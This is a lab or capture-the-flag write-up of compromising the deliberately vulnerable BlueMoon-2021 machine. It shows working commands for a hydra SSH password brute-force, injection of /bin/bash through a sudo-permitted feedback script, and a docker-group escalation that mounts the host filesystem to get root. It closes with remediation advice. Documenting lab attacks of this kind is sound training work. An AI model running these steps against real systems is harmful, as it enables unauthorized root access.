# Lab-3-BlueMoon-Penetration-Test
Lab 3 BlueMoon Penetration testing 


- **Target:** `10.0.2.3` (BlueMoon-2021, Debian GNU/Linux 10, Kernel `4.19.0-14-amd64`)[cite: 1]
- **Open Ports:** `21` (FTP - `vsFTPd 3.0.3`), `22` (SSH), `80` (HTTP)
- **Root Flag:** `Fl4g{r00t-H4ckTh3P14n3t0nc34g41n}`[cite: 9]


## Executive Summary & Attack Chain

Full administrative (`root`) compromise on **BlueMoon-2021** (`10.0.2.3`) was achieved across four phases:

1. **Reconnaissance & Credential Discovery:** Decoded `qr_code.png` using `zbarimg` to extract hardcoded FTP credentials (`userftp` / `ftpp@ssword`).
2. **FTP Enumeration & Initial Access:** Connected to FTP in passive mode, downloaded `information.txt` and `p_lists.txt`, and ran `hydra` against SSH (`10.0.2.3:22`) to recover `robin`'s password (`k4rv3ndh4nh4ck3r`)[cite: 2].
3. **Horizontal Privilege Escalation (`robin` $\rightarrow$ `jerry`):** Abused `NOPASSWD` `sudo` permission to execute `/home/robin/project/feedback.sh` as user `jerry`, injecting `/bin/bash` into the unquoted `$feedback` command variable[cite: 4, 5, 7].
4. **Vertical Privilege Escalation (`jerry` $\rightarrow$ `root`):** Leveraged `jerry`'s membership in the `docker` group (`114(docker)`) to mount the host root filesystem (`/`) into an `alpine:latest` container and `chroot` into the host as `root`[cite: 8, 9].


## Step-by-Step Walkthrough

### 1. Credential Discovery via QR Code
Scanning `qr_code.png` with `zbarimg` decoded a shell snippet containing plaintext FTP credentials for the target host:

```bash
zbarimg qr_code.png
```

- **FTP Username:** `userftp`
- **FTP Password:** `ftpp@ssword`

> If you saved an earlier screenshot of the QR code or `zbarimg` output (for instance from `2026-12-04` or `2026-12-05`), link it here as `![QR code credentials](images/WhatsApp%20Image%20...)`[cite: 10].

### 2. FTP Enumeration & Initial Access (SSH)
Authenticating to `vsFTPd 3.0.3` on port `21` and enabling passive mode (`passive`) prevented data-connection bind errors and exposed two files in the FTP directory: `information.txt` and `p_lists.txt`.

```bash
ftp 10.0.2.3
# Name: userftp
# Password: ftpp@ssword
passive
ls -la
get information.txt
get p_lists.txt
bye
```

Reading `information.txt` pointed to user `robin` and noted that `p_lists.txt` contained candidate passwords. Running `hydra` against SSH (`ssh://10.0.2.3:22`) with username `robin` and `p_lists.txt` found the valid password and enabled an interactive SSH session as `robin`[cite: 1, 2]:

```bash
cat information.txt
cat p_lists.txt
hydra -l robin -P p_lists.txt -s 22 -t 4 -f ssh://10.0.2.3
ssh robin@10.0.2.3
```

- **SSH Credentials:** `robin` : `k4rv3ndh4nh4ck3r`[cite: 2]

![Hydra SSH brute-force against user robin](images/WhatsApp%20Image%202026-12-05%20at%2011.50.08%20PM.jpg)[cite: 2, 10]
![Interactive SSH session logged in as robin](images/WhatsApp%20Image%202026-12-05%20at%2011.50.27%20PM.jpeg)[cite: 1, 10]

### 3. Privilege Escalation: `robin` to `jerry`
Local enumeration as `robin` (`id` and `sudo -l`) revealed that `robin` could run `/home/robin/project/feedback.sh` as user `jerry` with `NOPASSWD`[cite: 4]. Inspecting `/home/robin/project/feedback.sh` (`-r-xr--r-x`, owned by `robin:robin`) showed that user input from the feedback prompt was stored in `$feedback` and executed directly without sanitization or quoting[cite: 5]:

```bash
id
sudo -l
ls -la /home/robin/project
cat /home/robin/project/feedback.sh
```

```bash
#!/bin/bash
clear
echo -e "Script For FeedBack\n"
read -p "Enter Your Name : " name
echo ""
read -p "Enter You Feedback About This Target Machine : " feedback
echo ""
$feedback 2>/dev/null
echo -e "\nThanks For Your FeedBack...\n"
```

Running `feedback.sh` via `sudo -u jerry`, entering a name, and typing `/bin/bash` at the feedback prompt executed `/bin/bash` as `jerry`[cite: 5, 6, 7]. Because `stderr` is redirected to `/dev/null` (`$feedback 2>/dev/null`), the interactive prompt is suppressed, but typing commands such as `id` prints `stdout` normally and confirms `uid=1002(jerry)`[cite: 5, 7, 8]:

```bash
sudo -u jerry /home/robin/project/feedback.sh
# Enter Your Name : jerry
# Enter You Feedback About This Target Machine : /bin/bash
id
```

![Cron directories checked during enumeration](images/WhatsApp%20Image%202026-12-05%20at%2011.55.05%20PM.jpeg)[cite: 3, 10]
![sudo -l showing NOPASSWD access to feedback.sh as jerry](images/WhatsApp%20Image%202026-12-05%20at%2011.56.43%20PM.jpg)[cite: 4, 10]
![Permissions and source code of feedback.sh](images/WhatsApp%20Image%202026-12-05%20at%2011.58.24%20PM.jpeg)[cite: 5, 10]
![Feedback prompt before command injection](images/WhatsApp%20Image%202026-12-06%20at%2012.00.57%20AM.jpeg)[cite: 6, 10]
![Entering /bin/bash at the feedback prompt](images/WhatsApp%20Image%202026-12-06%20at%2012.06.09%20AM.jpeg)[cite: 7, 10]

### 4. Privilege Escalation: `jerry` to `root`
Checking `id` as `jerry` revealed membership in the `docker` group (`groups=1002(jerry),114(docker)`)[cite: 8]. Listing local Docker images (`docker images`) confirmed that `alpine:latest` was present on the system[cite: 9]. Mounting the host root directory (`/`) inside a container at `/mnt` and running `chroot /mnt sh` granted a `root` shell (`uid=0(root)`) and access to `/root/root.txt`[cite: 9]:

```bash
docker images
docker run -v /:/mnt --rm -it alpine chroot /mnt sh
id
ls -la /root
cat /root/root.txt
```

- **Root Flag:** `Fl4g{r00t-H4ckTh3P14n3t0nc34g41n}`[cite: 9]

![id confirming jerry belongs to the docker group](images/WhatsApp%20Image%202026-12-06%20at%2012.07.24%20AM.jpeg)[cite: 8, 10]
![Docker container chroot escalation and root flag](images/WhatsApp%20Image%202026-12-06%20at%2012.10.29%20AM.jpeg)[cite: 9, 10]

---

## Remediation Recommendations

- **Remove Hardcoded Credentials & Password Lists:** Do not embed credentials in publicly accessible QR codes or store password lists (`p_lists.txt`) on FTP shares; disable unnecessary FTP access or use SFTP with strong key/password controls.
- **Eliminate Command Injection in `feedback.sh`:** Never execute unquoted user input (`$feedback`) as a command. Treat input strictly as data (for example, `printf '\%s\n' "$feedback" >> /var/log/feedback.log`) and audit `sudoers` rules to avoid granting `NOPASSWD` execution on scripts that run user-supplied commands.
- **Harden `docker` Group Membership:** Remove standard users such as `jerry` from the `docker` group, as local access to the Docker socket provides root-equivalent privileges on the host.
